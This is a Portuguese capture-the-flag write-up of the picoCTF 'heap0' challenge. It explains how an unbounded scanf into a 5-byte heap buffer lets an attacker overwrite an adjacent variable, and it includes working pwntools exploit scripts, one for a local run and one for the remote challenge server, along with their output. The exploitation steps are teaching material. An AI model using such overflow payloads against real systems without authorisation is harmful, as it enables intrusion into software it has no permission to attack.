# heap0 — picoCTF (Write-up)

*Binary Exploitation · Heap Overflow*

## Descrição do Desafio

“heap0” é um desafio de exploração de binários (categoria *Binary Exploitation*) do picoCTF, disponibilizado através da instância da Cylab Academy em `chatelaine.cylabacademy.net`. O binário (`./chall`) aloca duas variáveis na heap e expõe um menu interativo para manipulação dessas variáveis, afirmando que os dados estão “seguros” por não estarem na stack.

## Reconhecimento

O primeiro passo foi executar o `checksec` sobre o binário:

```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH   Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    PIE enabled     No RPATH   No RUNPATH   53 Symbols     No    0               2               ./chall
```

Resumo das proteções:

| Proteção | Status |
| --- | --- |
| RELRO | Partial RELRO |
| Stack Canary | Não encontrado |
| NX | Habilitado |
| PIE | Habilitado |
| RPATH / RUNPATH | Nenhum |
| Fortify | Não habilitado |

Nenhuma dessas proteções é o foco deste desafio — a vulnerabilidade está na heap, não na stack. Ainda assim, vale citar que o NX impede a execução de shellcode em determinadas áreas da memória, o que se torna relevante em desafios que exigem ROP.

## Análise Estática (Ghidra)

Abrindo o binário no Ghidra, a função `main` revela o seguinte trecho relevante:

```c
input_data = malloc(5);
builtin_strncpy(input_data,"pico",5);
safe_var = malloc(5);
builtin_strncpy(safe_var,"bico",5);
```

Ambas as variáveis são alocadas na heap com apenas 5 bytes cada. O menu do programa não limita a quantidade de bytes que podem ser enviados pelo usuário. A opção 2 do menu escreve diretamente no buffer `input_data`:

```c
case 2:
    printf("Data for buffer: ");
    fflush(_stdout);
    __isoc99_scanf("%s",input_data);
    goto LAB_001014e3;
```

O uso de `scanf("%s", input_data)` não impõe nenhum limite de tamanho sobre a entrada, permitindo escrever além dos 5 bytes alocados para `input_data` e invadir a região de memória vizinha na heap — onde, em tese, `safe_var` não deveria ser alterada.

A função `check_win` mostra a condição de vitória:

```c
void check_win(void)
{
  iVar1 = strcmp(safe_var,"bico");
  if (iVar1 != 0) {
    puts("\nYOU WIN");
    __stream = fopen("flag.txt","r");
    fgets(acStack_48,0x40,__stream);
    puts(acStack_48);
    exit(0);
  }
  puts("Looks like everything is still secure!");
  puts("\nNo flage for you :(");
}
```

A flag só é liberada quando o conteúdo de `safe_var` deixa de ser igual à string `"bico"`.

## Estratégia de Exploração

Como `input_data` e `safe_var` são variáveis adjacentes na heap, é possível sobrescrever `safe_var` através de um overflow em `input_data`. Para isso, é necessário determinar a distância exata entre os dois endereços.

Executando o binário e escolhendo a opção 2 do menu, os endereços de ambas as variáveis são exibidos na tela inicial:

```
[*]   0x55cac5088420  ->   pico
[*]   0x55cac5088440  ->   bico
```

Subtraindo os dois endereços obtém-se uma distância de 32 bytes (0x20) entre o início de `input_data` e o início de `safe_var`:

```
0x55cac5088440
- 0x55cac5088420
------------------
     0x20  (32 bytes)
```

Esquema da heap:

```
+---------------------------------+-----------------------+
|        input_data (32 B)        |      safe_var (5 B)   |
|   "pico\0" + bytes do payload    |       "bico\0"        |
+---------------------------------+-----------------------+
^ 0x...420                        ^ 0x...440
          <----- 32 bytes ------->
```

Preenchendo os 32 bytes de `input_data` e escrevendo 1 byte a mais, esse byte extra atinge o início de `safe_var`, alterando seu conteúdo e fazendo com que `strcmp(safe_var, "bico")` deixe de retornar zero.

## Exploração

### Teste Local

Script para validar a hipótese do offset:

```python
from pwn import *

p = process('./chall')

payload = b'A' * 32 + b'X'

p.sendlineafter(b'Enter your choice: ', b'2')
p.sendlineafter(b'Data for buffer: ', payload)

p.sendlineafter(b'Enter your choice: ', b'4')

p.interactive()
```

Resultado da execução local:

```
[+] Starting local process './chall': pid 465590
[*] Switching to interactive mode

YOU WIN
[*] Got EOF while reading in interactive
$ x
[*] Process './chall' stopped with exit code -11 (SIGSEGV) (pid 465590)
[*] Got EOF while sending in interactive
```

A mensagem “YOU WIN” confirma que `safe_var` foi sobrescrita com sucesso, validando o offset de 32 bytes. O crash (SIGSEGV) logo em seguida é esperado, já que não existe um `flag.txt` real no ambiente local — o `fopen` retorna um ponteiro inválido e o `fgets` subsequente falha.

### Execução Remota

Com o offset validado, o script foi adaptado para se conectar ao servidor remoto fornecido para o desafio:

```python
from pwn import *

p = remote('chatelaine.cylabacademy.net',16954)

payload = b'A' * 32 + b'X'

p.sendlineafter(b'Enter your choice: ', b'2')
p.sendlineafter(b'Data for buffer: ', payload)

p.sendlineafter(b'Enter your choice: ', b'4')

p.interactive()
```

A execução contra o servidor remoto retornou a flag do desafio.

## Conclusão

A vulnerabilidade de “heap0” é um heap overflow causado pela ausência de limite de tamanho em `scanf("%s", input_data)`. Apesar de o programa afirmar que os dados estão “seguros” por estarem na heap em vez da stack, a adjacência entre `input_data` e `safe_var` na memória permite que o overflow de uma variável sobrescreva a outra, de forma análoga ao que ocorreria em um buffer overflow clássico na stack.
